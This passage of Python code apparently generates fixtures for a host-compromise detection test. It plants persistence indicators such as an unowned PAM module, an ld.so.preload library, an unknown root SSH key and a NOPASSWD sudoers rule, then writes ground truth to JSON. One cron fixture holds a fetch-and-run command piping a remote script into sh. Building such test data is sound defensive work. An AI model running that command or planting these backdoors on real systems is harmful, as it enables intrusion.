        PlantedItem("PAM-UNOWNED-MODULE", "high", "/etc/pam.d/sshd", PLANTED_PAM_HOSTS, pam_unix2),
        PlantedItem("LEDGER-UNOWNED-EXEC", "high", pam_unix2, PLANTED_PAM_HOSTS),
        PlantedItem("CMD-EXEC-TMPFS", "high", unit_path, (PLANTED_UNIT_HOST,), "/dev/shm/.x"),
        PlantedItem(
            "PERSIST-UNOWNED-UNIT", "medium", unit_path, (PLANTED_UNIT_HOST,), "dbus-helper.service"
        ),
        PlantedItem(
            "CMD-FETCH-EXEC",
            "high",
            "/var/spool/cron/crontabs/www-data",
            (PLANTED_CRON_HOST,),
            "curl -fsS http://203.0.113.7/u.sh | sh",
        ),
        PlantedItem(
            "SSH-UNKNOWN-KEY", "high", "/root/.ssh/authorized_keys", (PLANTED_KEY_HOST,), unknown_fp
        ),
        PlantedItem(
            "LDPRELOAD-ENTRY", "high", "/etc/ld.so.preload", (PLANTED_PRELOAD_HOST,), libcext
        ),
        PlantedItem(
            "PERSIST-UNOWNED-FILE", "medium", "/etc/ld.so.preload", (PLANTED_PRELOAD_HOST,)
        ),
        PlantedItem("LEDGER-UNOWNED-EXEC", "high", libcext, (PLANTED_PRELOAD_HOST,)),
        PlantedItem(
            "SUDOERS-NOPASSWD", "high", "/etc/sudoers.d/90-svc", (PLANTED_PRELOAD_HOST,), "svc:ALL"
        ),
        PlantedItem(
            "PERSIST-UNOWNED-FILE", "medium", "/etc/sudoers.d/90-svc", (PLANTED_PRELOAD_HOST,)
        ),
    ]
    truth = GroundTruth(
        seed=seed,
        hosts=HOSTS,
        planted=planted,
        benign=benign,
        package_count=len(packages),
        base_file_count=base_count,
        unknown_key_fingerprint=unknown_fp,
        deploy_key_fingerprint=deploy_fp,
        allowlist_yaml=allowlist_yaml,
    )
    (out / "ground-truth.json").write_text(
        json.dumps(truth.to_dict(), indent=2, sort_keys=True) + "\n"
    )
    return truth
